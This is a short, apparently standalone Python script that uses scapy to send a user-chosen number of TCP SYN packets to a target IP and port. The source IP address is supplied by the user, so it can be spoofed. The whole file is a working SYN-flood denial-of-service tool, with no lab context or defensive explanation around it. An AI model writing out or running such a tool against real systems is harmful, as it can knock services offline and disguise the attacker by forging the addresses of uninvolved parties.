#!/usr/bin/env python3
import sys
from scapy.all import *

if len(sys.argv) != 5:
    print("Usage:", sys.argv[0], "source_IP dest_IP dest_port count")
    sys.exit(1)

srcIP = sys.argv[1]
destIP = sys.argv[2]
destPort = int(sys.argv[3])
count = int(sys.argv[4])

print("Sending", count, "SYN packets from", srcIP, "to", destIP + ":" + str(destPort))

for i in range(count):
    ip_header = IP(src=srcIP, dst=destIP)
    tcp_header = TCP(flags="S", sport=RandShort(), dport=destPort)
    packet = ip_header / tcp_header
    try:
        send(packet, verbose=False)
        if i % 10 == 0:
            print("Sent", i+1, "packets...", end="\r")
    except Exception as e:
        print("Error:", e)
        sys.exit(1)

print("\nDone! Sent", count, "packets.")
